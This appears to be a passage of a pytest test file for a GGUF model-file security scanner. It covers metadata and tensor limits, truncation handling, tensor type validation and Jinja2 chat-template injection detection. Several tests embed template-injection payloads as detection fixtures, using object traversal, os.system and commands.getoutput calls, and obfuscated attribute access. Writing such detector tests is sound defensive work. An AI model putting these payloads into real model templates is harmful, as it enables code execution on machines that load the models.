def test_gguf_scanner_duplicate_and_key_limit_ignore_s902_severity_override(tmp_path: Path) -> None:
    path = tmp_path / "benign-duplicate-template-key-limit-severity-override.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [
            ("tokenizer.chat_template", "{{ message['content'] }}"),
            ("tokenizer.chat_template", "{{ message['role'] }}"),
        ],
        declared_count=3,
    )

    set_config(ModelAuditConfig(severity={"S902": Severity.CRITICAL}))
    try:
        direct = GgufScanner(config={"gguf_max_metadata_keys": 2}).scan(str(path))
        aggregate = scan_model_directory_or_file(
            str(path),
            cache_enabled=False,
            gguf_max_metadata_keys=2,
        )
    finally:
        reset_config()

    checks_by_name = {check.name: check for check in direct.checks}
    assert checks_by_name["GGUF Duplicate Metadata Keys"].rule_code is None
    assert checks_by_name["GGUF Duplicate Metadata Keys"].severity == IssueSeverity.INFO
    assert checks_by_name["GGUF Metadata Resource Limits"].rule_code is None
    assert checks_by_name["GGUF Metadata Resource Limits"].severity == IssueSeverity.INFO
    _assert_no_warning_or_critical_issues(direct)
    assert GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    _assert_inconclusive_exit2(aggregate, GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON)
    assert GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON in _single_file_metadata(aggregate)["scan_outcome_reasons"]


def test_gguf_scanner_scans_malicious_template_before_truncated_metadata(tmp_path: Path) -> None:
    path = tmp_path / "trailing-truncated-template.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [("tokenizer.chat_template", "{{ ''.__class__.__mro__[1].__subclasses__() }}")],
        declared_count=2,
    )

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert GGUF_PARSE_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert _failed_checks(direct, "Jinja2 Template Injection Detection")
    assert determine_exit_code(aggregate) == 1


def test_gguf_scanner_reports_duplicate_key_before_truncated_duplicate_value(tmp_path: Path) -> None:
    path = tmp_path / "truncated-duplicate-template.gguf"
    key = "tokenizer.chat_template"
    _write_gguf_string_metadata_entries(
        path,
        [(key, "{{ message['content'] }}")],
        declared_count=2,
    )
    with path.open("ab") as f:
        encoded_key = key.encode("utf-8")
        f.write(struct.pack("<Q", len(encoded_key)))
        f.write(encoded_key)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert GGUF_PARSE_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert any(check.name == "GGUF Duplicate Metadata Keys" for check in direct.checks)
    _assert_inconclusive_exit2(aggregate, GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON)


def test_gguf_metadata_array_item_limit_is_inconclusive_and_not_cached(tmp_path: Path) -> None:
    path = tmp_path / "bounded-array.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [("test.array", 9, _encode_gguf_array(0, b"\x01\x02", 2))],
    )

    direct = GgufScanner(config={"gguf_max_metadata_array_items": 1}).scan(str(path))
    aggregate = scan_model_directory_or_file(
        str(path),
        cache_enabled=False,
        gguf_max_metadata_array_items=1,
    )

    assert direct.success is False
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in direct.issues)
    assert any(
        check.name == "GGUF Metadata Resource Limits"
        and check.details["max_metadata_array_items"] == 1
        and check.details["scan_outcome_reason"] == GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON
        for check in direct.checks
    )
    _assert_inconclusive_exit2(aggregate, GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON)
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "array-cache",
        GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON,
        gguf_max_metadata_array_items=1,
    )


def test_gguf_metadata_byte_limit_is_inconclusive(tmp_path: Path) -> None:
    path = tmp_path / "bounded-metadata-bytes.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [("test.string", 8, _encode_gguf_string("benign value"))],
    )

    direct = GgufScanner(config={"gguf_max_metadata_bytes": 8}).scan(str(path))
    aggregate = scan_model_directory_or_file(
        str(path),
        cache_enabled=False,
        gguf_max_metadata_bytes=8,
    )

    assert direct.success is False
    assert any(
        check.name == "GGUF Metadata Resource Limits" and check.details["max_metadata_bytes"] == 8
        for check in direct.checks
    )
    _assert_inconclusive_exit2(aggregate, GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON)


def test_gguf_metadata_limit_ignores_s902_severity_override(tmp_path: Path) -> None:
    path = tmp_path / "bounded-array-severity-override.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [("test.array", 9, _encode_gguf_array(0, b"\x01\x02", 2))],
    )

    set_config(ModelAuditConfig(severity={"S902": Severity.CRITICAL}))
    try:
        direct = GgufScanner(config={"gguf_max_metadata_array_items": 1}).scan(str(path))
        aggregate = scan_model_directory_or_file(
            str(path),
            cache_enabled=False,
            gguf_max_metadata_array_items=1,
        )
    finally:
        reset_config()

    limit_checks = [check for check in direct.checks if check.name == "GGUF Metadata Resource Limits"]
    assert len(limit_checks) == 1
    assert limit_checks[0].severity == IssueSeverity.INFO
    assert limit_checks[0].rule_code is None
    _assert_no_warning_or_critical_issues(direct)
    _assert_inconclusive_exit2(aggregate, GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON)


def test_gguf_extract_metadata_reports_bounded_partial_results(tmp_path: Path) -> None:
    path = tmp_path / "bounded-extracted-metadata.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [
            ("general.architecture", 8, _encode_gguf_string("llama")),
            ("tokenizer.chat_template", 8, _encode_gguf_string("{{ messages }}")),
            ("test.array", 9, _encode_gguf_array(0, b"\x01\x02", 2)),
        ],
    )

    metadata = GgufScanner(config={"gguf_max_metadata_array_items": 1}).extract_metadata(str(path))

    assert metadata["architecture"] == "llama"
    assert metadata["model_info"]["tokenizer_chat_template"] == "{{ messages }}"
    assert metadata["metadata_count"] == 3
    assert "exceeds per-array limit 1" in metadata["error_reading_metadata"]


def test_gguf_total_metadata_array_item_limit_is_inconclusive(tmp_path: Path) -> None:
    path = tmp_path / "bounded-total-array-items.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [
            ("test.first", 9, _encode_gguf_array(0, b"\x01", 1)),
            ("test.second", 9, _encode_gguf_array(0, b"\x02", 1)),
        ],
    )

    direct = GgufScanner(config={"gguf_max_total_metadata_array_items": 1}).scan(str(path))

    assert direct.success is False
    assert any(
        check.name == "GGUF Metadata Resource Limits" and check.details["max_total_metadata_array_items"] == 1
        for check in direct.checks
    )
    assert GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]


def test_gguf_scanner_keeps_malicious_template_found_before_array_limit(tmp_path: Path) -> None:
    path = tmp_path / "template-before-array-limit.gguf"
    _write_gguf_raw_metadata_entries(
        path,
        [
            ("tokenizer.chat_template", 8, _encode_gguf_string("{{ ''.__class__.__mro__[1].__subclasses__() }}")),
            ("test.array", 9, _encode_gguf_array(0, b"\x01\x02", 2)),
        ],
    )

    direct = GgufScanner(config={"gguf_max_metadata_array_items": 1}).scan(str(path))
    aggregate = scan_model_directory_or_file(
        str(path),
        cache_enabled=False,
        gguf_max_metadata_array_items=1,
    )

    assert GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert _failed_checks(direct, "Jinja2 Template Injection Detection")
    assert determine_exit_code(aggregate) == 1


def test_gguf_scanner_keeps_malicious_template_found_before_key_count_limit(tmp_path: Path) -> None:
    path = tmp_path / "template-before-key-count-limit.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [("tokenizer.chat_template", "{{ ''.__class__.__mro__[1].__subclasses__() }}")],
        declared_count=2,
    )

    direct = GgufScanner(config={"gguf_max_metadata_keys": 1}).scan(str(path))
    aggregate = scan_model_directory_or_file(
        str(path),
        cache_enabled=False,
        gguf_max_metadata_keys=1,
    )

    assert GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    assert _failed_checks(direct, "Jinja2 Template Injection Detection")
    assert determine_exit_code(aggregate) == 1


def test_gguf_nested_metadata_array_depth_limit_is_inconclusive(tmp_path: Path) -> None:
    path = tmp_path / "deep-array.gguf"
    leaf = _encode_gguf_array(0, b"\x01", 1)
    nested = _encode_gguf_array(9, _encode_gguf_array(9, leaf, 1), 1)
    _write_gguf_raw_metadata_entries(path, [("test.array", 9, nested)])

    direct = GgufScanner(config={"gguf_max_metadata_array_depth": 2}).scan(str(path))
    aggregate = scan_model_directory_or_file(
        str(path),
        cache_enabled=False,
        gguf_max_metadata_array_depth=2,
    )

    assert direct.success is False
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in direct.issues)
    _assert_inconclusive_exit2(aggregate, GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON)


def test_gguf_tensor_information_byte_limit_is_inconclusive(tmp_path: Path) -> None:
    path = tmp_path / "bounded-tensor-info.gguf"
    _write_gguf_with_tensor_type(path, tensor_type=0)

    direct = GgufScanner(config={"gguf_max_tensor_info_bytes": 4}).scan(str(path))
    aggregate = scan_model_directory_or_file(
        str(path),
        cache_enabled=False,
        gguf_max_tensor_info_bytes=4,
    )

    assert direct.success is False
    assert any(
        check.name == "GGUF Tensor Resource Limits" and check.details["max_tensor_info_bytes"] == 4
        for check in direct.checks
    )
    _assert_inconclusive_exit2(aggregate, GGUF_TENSOR_LIMIT_INCONCLUSIVE_REASON)


@pytest.mark.parametrize("declared", [50_001, 2**31])
def test_gguf_rejects_excessive_tensor_count_before_parsing(tmp_path: Path, declared: int) -> None:
    path = tmp_path / "too-many-tensors.gguf"
    with path.open("wb") as stream:
        _write_gguf_v3_header(stream, tensor_count=declared, metadata_count=0)

    result = scan_model_directory_or_file(str(path), cache_enabled=False)

    _assert_inconclusive_exit2(result, GGUF_TENSOR_LIMIT_INCONCLUSIVE_REASON)
    assert "tensors" not in _single_file_metadata(result)
    (limit,) = [check for check in result.checks if check.name == "GGUF Tensor Resource Limits"]
    assert limit.details["declared_tensors"] == declared
    assert limit.details["max_tensors"] == 50_000


def test_gguf_validates_tensors_omitted_from_report(tmp_path: Path) -> None:
    path = tmp_path / "capped.gguf"
    records = [(b"first", 0, (8,), 0), (b"second", 0, (8,), 32), (b"truncated", 0, (8,), 64)]
    _write_gguf_with_tensor_records(path, records, data_size=95)

    result = GgufScanner(config={"gguf_max_reported_tensors": 1}).scan(str(path))

    assert result.success
    assert result.metadata["n_tensors"] == 3
    assert result.metadata["tensors"] == [{"name": "first", "type": 0, "dims": [8]}]
    assert result.metadata["tensor_count_reported"] == 1
    assert result.metadata["tensor_metadata_truncated"] is True
    assert result.metadata["max_reported_tensors"] == 1
    bounds = [check for check in result.checks if check.name == "Tensor Data Bounds Check"]
    assert [(check.details["tensor_name"], check.severity) for check in bounds] == [
        ("truncated", IssueSeverity.WARNING)
    ]


@pytest.mark.parametrize("tail", [b"\0", b"!"])
def test_gguf_tail_starts_after_unreported_quantized_tensor(tmp_path: Path, tail: bytes) -> None:
    path = tmp_path / "quantized.gguf"
    # The report omits the final Q4_0 block (32 elements in 18 bytes).
    records = [(b"first", 0, (8,), 0), (b"last", 2, (32,), 32)]
    _write_gguf_with_tensor_records(path, records, data_size=32 + 18)
    with path.open("ab") as stream:
        stream.write(tail)

    result = GgufScanner(config={"gguf_max_reported_tensors": 1}).scan(str(path))

    assert result.metadata["tensor_metadata_truncated"]
    if tail == b"\0":
        _assert_no_warning_or_critical_issues(result)
    else:
        (check,) = _failed_checks(result, "GGUF Trailing Content Validation")
        assert check.severity == IssueSeverity.WARNING
        assert check.details["logical_end"] == path.stat().st_size - 1
        assert check.details["trailing_bytes"] == 1


def test_gguf_streaming_tensor_parse_preserves_excessive_dimension_finding(tmp_path: Path) -> None:
    path = tmp_path / "excessive-dimensions-missing-data.gguf"
    with path.open("wb") as f:
        _write_gguf_v3_header(f, tensor_count=1, metadata_count=0)
        name = b"huge_rank"
        f.write(struct.pack("<Q", len(name)))
        f.write(name)
        f.write(struct.pack("<I", 1001))

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert any(
        check.name == "Tensor Dimension Validation" and check.severity == IssueSeverity.CRITICAL
        for check in direct.checks
    )
    assert any(check.name == "Tensor Data Section Bounds" for check in direct.checks)
    assert determine_exit_code(aggregate) == 1


def test_gguf_tensor_limit_ignores_s902_severity_override(tmp_path: Path) -> None:
    path = tmp_path / "bounded-tensor-info-severity-override.gguf"
    _write_gguf_with_tensor_type(path, tensor_type=0)

    set_config(ModelAuditConfig(severity={"S902": Severity.CRITICAL}))
    try:
        direct = GgufScanner(config={"gguf_max_tensor_info_bytes": 4}).scan(str(path))
        aggregate = scan_model_directory_or_file(
            str(path),
            cache_enabled=False,
            gguf_max_tensor_info_bytes=4,
        )
    finally:
        reset_config()

    limit_checks = [check for check in direct.checks if check.name == "GGUF Tensor Resource Limits"]
    assert len(limit_checks) == 1
    assert limit_checks[0].severity == IssueSeverity.INFO
    assert limit_checks[0].rule_code is None
    _assert_no_warning_or_critical_issues(direct)
    _assert_inconclusive_exit2(aggregate, GGUF_TENSOR_LIMIT_INCONCLUSIVE_REASON)


def test_gguf_scanner_fails_closed_on_oversized_chat_templates(tmp_path: Path) -> None:
    path = create_mock_gguf(
        tmp_path / "large-template.gguf",
        metadata={"tokenizer.chat_template": "{{ content }}" * 10000},
    )

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path))

    assert direct.success is False
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(
        "analysis incomplete" in check.message.lower()
        and check.details["reason"] == "jinja2_template_size_limit_exceeded"
        for check in _failed_checks(direct, "Template Size Limit")
    )
    assert not any(check.name == "Jinja2 SSTI Analysis" for check in direct.checks)
    assert _failed_metadata_value_checks(direct) == []
    _assert_inconclusive_exit2(aggregate, "jinja2_template_size_limit_exceeded")


@pytest.mark.parametrize(
    ("payload", "expected_pattern"),
    [
        ("{{ ''.__class__.__mro__[1].__subclasses__() }}", "jinja2_object_traversal"),
        ("{{ request|attr('__class__') }}", "jinja2_obfuscation"),
    ],
)
def test_gguf_oversized_chat_template_with_ssti_primitive_keeps_metadata_evidence(
    tmp_path: Path,
    payload: str,
    expected_pattern: str,
) -> None:
    template = payload + ("{{ content }}" * 100)
    path = create_mock_gguf(
        tmp_path / "large-malicious-template.gguf",
        metadata={"tokenizer.chat_template": template},
    )

    result = GgufScanner(config={"max_template_size": 64}).scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert any(
        check.details["evidence_type"] == "template_injection" and check.details["pattern"] == expected_pattern
        for check in checks
    )
    assert _failed_checks(result, "Template Size Limit")


def test_gguf_oversized_chat_template_ignores_inert_injection_examples(tmp_path: Path) -> None:
    template = (
        "{% macro format_message(message) %}{{ message }}{% endmacro %}"
        "{% set instructions %}Follow these commands. Use the standard format (brief answer).{% endset %}"
        "{{ instructions }}{{ 'This output mentions commands. and format (short).' }}"
        "{% raw %}{{ format (example) }}{% endraw %}"
        "{# {{ commands. example }} #}"
    )
    path = create_mock_gguf(tmp_path / "instructions.gguf", metadata={"tokenizer.chat_template": template})

    direct = GgufScanner(config={"max_template_size": 64}).scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False, max_template_size=64)

    assert _failed_metadata_value_checks(direct) == []
    assert _failed_checks(direct, "Template Size Limit")
    _assert_inconclusive_exit2(aggregate, "jinja2_template_size_limit_exceeded")


@pytest.mark.parametrize(
    ("payload", "pattern", "match"),
    [
        ("{{ commands.getoutput(command) }}", "critical_injection", "commands."),
        ("{% macro format_message(x=requests.get(url)) %}{{ x }}{% endmacro %}", "critical_injection", "requests."),
        ("{{ {'a': {'b': 1}} and os.system(command) }}", "critical_injection", "os.system("),
        ("{{ commands. handler(value) }}", "critical_injection", "commands."),
        ("{{ format (value) }}", "obfuscation", "format ("),
        ("{% set key %}{{ \"{{ '{0[secret]}'. format (data) }}\" }}{% endset %}", "obfuscation", "format ("),
        (
            "{% set code %}{% raw %}{{ format (x) }}{% endraw %}{% endset %}{{ env.from_string(code) }}",
            "obfuscation",
            "format (",
        ),
        ("{% set source %}{{ 'commands.getoutput(x)' }}{% endset %}", "critical_injection", "commands."),
        (
            "{% set key %}__class__.__mro__{% endset %}{{ data|map(attribute=key) }}",
            "object_traversal",
            "__class__.__mro__",
        ),
        (r"{{ obj[prefix ~ '\x5fclass__'] }}", "obfuscation", r"\x5f"),
        (
            "{% set code = '{{ os.system(cmd) }}' %}{{ env.from_string(code).render() }}",
            "critical_injection",
            "os.system(",
        ),
        ("{{ things|map(attribute='__class__.__mro__') }}", "object_traversal", "__class__.__mro__"),
        ("{{ env.from_string('{{ os.system(cmd) }}').render() }}", "critical_injection", "os.system("),
        ("{{ ''['__class__'] }}", "obfuscation", "['__class__']"),
        ("{{ obj['__class__'] }}", "obfuscation", "['__class__']"),
        (r"{{ obj | attr('\x5f\x5fclass\x5f\x5f') }}", "obfuscation", r"\x5f"),
    ],
)
def test_gguf_oversized_chat_template_reports_late_executable_evidence(
    tmp_path: Path, payload: str, pattern: str, match: str
) -> None:
    prefix = "π" * 190_000 + "Quoted instructions. {# harmless comment #}"
    path = create_mock_gguf(tmp_path / "late.gguf", metadata={"tokenizer.chat_template": prefix + payload})

    result = GgufScanner().scan(str(path))

    [check] = _failed_metadata_value_checks(result)
    assert check.details["pattern"] == f"jinja2_{pattern}"
    assert check.details["match_offset"] == len(prefix) + payload.index(match)
    assert re.match(check.details["matched_pattern"], match, re.IGNORECASE)
    assert result.success is False
    assert "jinja2_template_size_limit_exceeded" in result.metadata["scan_outcome_reasons"]


def test_gguf_scanner_propagates_jinja_sandbox_budget_inconclusive(tmp_path: Path) -> None:
    pytest.importorskip("jinja2.sandbox")
    path = create_mock_gguf(
        tmp_path / "sandbox-budget.gguf",
        metadata={"tokenizer.chat_template": "{{ 'A' * 1000000 }}"},
    )
    config = {
        "sandbox_render_max_output_chars": 16,
        "sandbox_render_timeout_seconds": 2,
    }

    direct = GgufScanner(config=config).scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), config={**config, "cache_scan_results": False})

    assert direct.success is False
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "jinja2_sandbox_render_budget_exceeded" in direct.metadata["scan_outcome_reasons"]
    assert any(
        check.details["template_location"].endswith(":tokenizer.chat_template")
        for check in _failed_checks(direct, "Template Sandbox Safety Probe")
    )
    _assert_inconclusive_exit2(aggregate, "jinja2_sandbox_render_budget_exceeded")


def test_gguf_scanner_preserves_duplicate_reason_with_oversized_chat_template(tmp_path: Path) -> None:
    path = tmp_path / "duplicate-large-template.gguf"
    _write_gguf_string_metadata_entries(
        path,
        [
            ("tokenizer.chat_template", "{{ content }}" * 10000),
            ("tokenizer.chat_template", "{{ message['content'] }}"),
        ],
    )

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    reasons = direct.metadata["scan_outcome_reasons"]
    assert GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON in reasons
    assert "jinja2_template_size_limit_exceeded" in reasons
    assert _failed_checks(direct, "Template Size Limit")
    _assert_inconclusive_exit2(aggregate, GGUF_DUPLICATE_METADATA_INCONCLUSIVE_REASON)
    assert "jinja2_template_size_limit_exceeded" in _single_file_metadata(aggregate)["scan_outcome_reasons"]


def test_gguf_oversized_chat_template_uncached_rerun_preserves_exit2(tmp_path: Path) -> None:
    path = create_mock_gguf(
        tmp_path / "large-template.gguf",
        metadata={"tokenizer.chat_template": "{{ content }}" * 10000},
    )

    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "cache",
        "jinja2_template_size_limit_exceeded",
    )


def test_gguf_tensor_data_respects_declared_alignment(tmp_path: Path) -> None:
    path = tmp_path / "aligned.gguf"
    _write_aligned_gguf(path, 128)
    result = GgufScanner().scan(str(path))
    assert result.success
    assert not result.issues
    assert result.metadata["n_tensors"] == 1
    assert result.metadata["tensors"] == [{"name": "weight", "type": 0, "dims": [8]}]


def test_gguf_scanner_large_kv_count(tmp_path: Path) -> None:
    """Test detection of suspiciously large KV counts."""
    path = tmp_path / "bad.gguf"
    _write_minimal_gguf(path, n_kv=2**31)
    result = GgufScanner().scan(str(path))
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert GGUF_METADATA_LIMIT_INCONCLUSIVE_REASON in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "GGUF Metadata Resource Limits" and check.details["declared_metadata_keys"] == 2**31
        for check in result.checks
    )


def test_gguf_truncated_metadata_returns_exit2(tmp_path: Path) -> None:
    path = tmp_path / "truncated_metadata.gguf"
    with path.open("wb") as f:
        _write_gguf_v3_header(f, tensor_count=0, metadata_count=5)

    direct = GgufScanner().scan(str(path))
    assert direct.success is False
    assert direct.has_errors is False
    assert any(issue.severity == IssueSeverity.INFO for issue in direct.issues)
    assert GGUF_PARSE_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "cache",
        GGUF_PARSE_INCONCLUSIVE_REASON,
    )


# Mixed IQ3_S, IQ4_XS and BF16 descriptors from the rank-250 regression, with 32-byte aligned offsets.
_RANK_250_TENSORS = [
    (b"blk.0.attn_q.weight.iq3_s", 21, (256,), 0),
    (b"blk.0.attn_k.weight.iq4_xs", 23, (256,), 128),
    (b"blk.0.ffn_norm.weight.bf16", 30, (8,), 288),
]


@pytest.mark.parametrize(("data_size", "exit_code", "risk"), [(304, 0, "0"), (303, 1, "2")])
def test_gguf_mixed_tensors_reach_asset_and_sbom(tmp_path: Path, data_size: int, exit_code: int, risk: str) -> None:
    path = tmp_path / "weights.gguf"
    _write_gguf_with_tensor_records(path, _RANK_250_TENSORS, data_size=data_size)

    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert aggregate.success
    assert determine_exit_code(aggregate) == exit_code
    (asset,) = aggregate.assets
    assert asset.type == "gguf"
    assert asset.tensors == ["blk.0.attn_q.weight.iq3_s", "blk.0.attn_k.weight.iq4_xs", "blk.0.ffn_norm.weight.bf16"]
    assert _single_file_metadata(aggregate)["tensors"] == [
        {"name": "blk.0.attn_q.weight.iq3_s", "type": 21, "dims": [256]},
        {"name": "blk.0.attn_k.weight.iq4_xs", "type": 23, "dims": [256]},
        {"name": "blk.0.ffn_norm.weight.bf16", "type": 30, "dims": [8]},
    ]
    sbom = json.loads(generate_sbom_pydantic([str(path)], aggregate))
    (component,) = sbom["components"]
    assert component["name"] == path.name
    assert component["type"] == "machine-learning-model"
    assert component["hashes"] == [{"alg": "SHA-256", "content": hashlib.sha256(path.read_bytes()).hexdigest()}]
    properties = {prop["name"]: prop["value"] for prop in component["properties"]}
    assert properties["size"] == str(path.stat().st_size)
    assert properties["security:scanned"] == "true"
    assert properties["security:scanner"] == "ModelAudit"
    assert properties["risk_score"] == risk


def test_gguf_rank250_current_types_do_not_mask_unknown_future_type(tmp_path: Path) -> None:
    path = tmp_path / "future.gguf"
    tensors = [*_RANK_250_TENSORS, (b"blk.0.future.weight", 999, (8,), 320)]
    _write_gguf_with_tensor_records(path, tensors, data_size=352)

    result = scan_model_directory_or_file(str(path), cache_enabled=False)

    _assert_inconclusive_exit2(result, GGUF_STRUCTURE_INCONCLUSIVE_REASON)
    assert not result.has_errors
    (check,) = [check for check in result.checks if check.name == "Tensor Type Validation"]
    assert check.status == CheckStatus.FAILED
    assert check.details["tensor_type"] == 999
    assert check.details["tensor_name"] == "blk.0.future.weight"
    assert any("unknown ggml type 999" in issue.message.lower() for issue in result.issues)
    _assert_no_warning_or_critical_issues(result)


@pytest.mark.parametrize(
    ("tensor_type", "name", "dims", "data_size"),
    [
        (12, "q4_k", (256, 2), 288),
        (16, "iq2_xxs", (256, 2), 132),
        (17, "iq2_xs", (256,), 74),
        (18, "iq3_xxs", (256,), 98),
        (19, "iq1_s", (256,), 50),
        (20, "iq4_nl", (32, 2), 36),
        (21, "iq3_s", (256,), 110),
        (22, "iq2_s", (256,), 82),
        (23, "iq4_xs", (256,), 136),
        (24, "i8", (1,), 1),
        (25, "i16", (1,), 2),
        (26, "i32", (1,), 4),
        (27, "i64", (1,), 8),
        (28, "f64", (1,), 8),
        (29, "iq1_m", (256,), 56),
        (30, "bf16", (1,), 2),
        (31, "q4_0_4_4", (32, 4), 72),
        (32, "q4_0_4_8", (32, 4, 2), 144),
        (33, "q4_0_8_8", (32, 8, 2, 2), 576),
        (34, "tq1_0", (256,), 54),
        (35, "tq2_0", (256,), 66),
        (39, "mxfp4", (32,), 17),
        (40, "nvfp4", (64,), 36),
        (41, "q1_0", (128,), 18),
        (42, "q2_0", (64,), 18),
        (43, "f8_e4m3", (1,), 1),
    ],
)
def test_gguf_tensor_requires_exact_payload(
    tmp_path: Path, tensor_type: int, name: str, dims: tuple[int, ...], data_size: int
) -> None:
    path = tmp_path / "weight.gguf"
    _write_gguf_with_tensor_type(path, tensor_type, tensor_name=name.encode(), dims=dims, tensor_data_size=data_size)
    complete = GgufScanner().scan(str(path))

    assert complete.success
    assert complete.metadata["tensors"] == [{"name": name, "type": tensor_type, "dims": list(dims)}]
    assert not complete.issues

    path.write_bytes(path.read_bytes()[:-1])
    short = GgufScanner().scan(str(path))

    (bounds,) = [check for check in short.checks if check.name == "Tensor Data Bounds Check"]
    assert bounds.status == CheckStatus.FAILED
    assert bounds.severity == IssueSeverity.WARNING
    assert bounds.details["tensor_name"] == name
    assert bounds.details["expected"] == data_size


@pytest.mark.parametrize(
    ("tensor_type", "block_width", "data_size"),
    [(12, 256, 144), (16, 256, 66), (20, 32, 18)],
    ids=["q4_k", "iq2_xxs", "iq4_nl"],
)
def test_gguf_block_cannot_span_rows(tmp_path: Path, tensor_type: int, block_width: int, data_size: int) -> None:
    path = tmp_path / "split-rows.gguf"
    _write_gguf_with_tensor_type(path, tensor_type, dims=(1, block_width), tensor_data_size=data_size)

    result = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert determine_exit_code(result) == 1
    (alignment,) = [check for check in result.checks if check.name == "Tensor Block Alignment Check"]
    assert alignment.status == CheckStatus.FAILED
    assert alignment.details["row_width"] == 1
    assert alignment.details["block_size"] == block_width


@pytest.mark.parametrize(
    ("tensor_type", "row_group", "dims", "data_size"),
    [
        (31, 4, (32,), 18),
        (32, 4, (32, 3), 54),
        (33, 8, (32, 7), 126),
        (31, 4, (32, 2, 2), 72),
        (33, 8, (32, 4, 2, 2), 288),
    ],
)
def test_gguf_retired_interleaved_layout_requires_whole_groups_in_each_matrix(
    tmp_path: Path, tensor_type: int, row_group: int, dims: tuple[int, ...], data_size: int
) -> None:
    # Types 31-33 pack 4 or 8 rows together. Complete groups across matrices still leave partial groups within each.
    path = tmp_path / "partial.gguf"
    _write_gguf_with_tensor_type(path, tensor_type, dims=dims, tensor_data_size=data_size)

    result = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert result.success
    assert determine_exit_code(result) == 1
    assert not any(check.name == "Tensor Data Bounds Check" for check in result.checks)
    (alignment,) = [check for check in result.checks if check.name == "Tensor Block Alignment Check"]
    assert alignment.status == CheckStatus.FAILED
    assert alignment.details["rows"] == (dims[1] if len(dims) > 1 else 1)
    assert alignment.details["row_group"] == row_group


@pytest.mark.parametrize("tensor_type", [4, 5, 36, 37, 38, 44, 142])
def test_gguf_retired_and_foreign_tensor_types_stay_inconclusive(tmp_path: Path, tensor_type: int) -> None:
    path = tmp_path / "foreign.gguf"
    _write_gguf_with_tensor_type(path, tensor_type=tensor_type)

    result = scan_model_directory_or_file(str(path), cache_enabled=False)

    _assert_inconclusive_exit2(result, GGUF_STRUCTURE_INCONCLUSIVE_REASON)
    (check,) = [check for check in result.checks if check.name == "Tensor Type Validation"]
    assert check.status == CheckStatus.FAILED
    assert check.details["tensor_type"] == tensor_type
    _assert_no_warning_or_critical_issues(result)


def test_gguf_truncated_tensor_dimensions_are_parse_inconclusive(tmp_path: Path) -> None:
    path = tmp_path / "truncated_tensor_dimensions.gguf"
    with path.open("wb") as f:
        _write_gguf_v3_header(f, tensor_count=1, metadata_count=0)
        name = b"truncated_dims"
        f.write(struct.pack("<Q", len(name)))
        f.write(name)
        f.write(struct.pack("<I", 2))
        f.write(struct.pack("<Q", 8))

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.success is False
    assert "tensors" not in direct.metadata
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert GGUF_PARSE_INCONCLUSIVE_REASON in direct.metadata["scan_outcome_reasons"]
    parse_checks = [check for check in direct.checks if check.name == "GGUF Tensor Parsing"]
    assert len(parse_checks) == 1
    assert parse_checks[0].status == CheckStatus.FAILED
    assert parse_checks[0].details["error_type"] in {"error", "ValueError"}
    _assert_no_warning_or_critical_issues(direct)
    _assert_inconclusive_exit2(aggregate, GGUF_PARSE_INCONCLUSIVE_REASON)


def test_gguf_unknown_tensor_type_uncached_rerun_preserves_exit2(
    tmp_path: Path,
) -> None:
